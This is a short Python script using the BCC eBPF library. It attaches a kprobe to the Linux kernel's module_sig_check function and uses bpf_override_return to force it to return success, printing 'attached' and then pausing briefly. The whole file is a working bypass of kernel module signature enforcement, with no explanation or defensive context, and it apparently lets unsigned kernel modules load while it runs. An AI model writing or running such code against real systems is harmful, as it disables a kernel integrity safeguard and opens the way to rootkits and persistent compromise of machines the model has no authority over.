from bcc import BPF
import time,sys
src = """
#include <uapi/linux/ptrace.h>
int kprobe__module_sig_check(void *ctx) {
    bpf_override_return(ctx, 0);
    return 0;
}
"""
b = BPF(text=src)
print("attached")
sys.stdout.flush()
time.sleep(3)
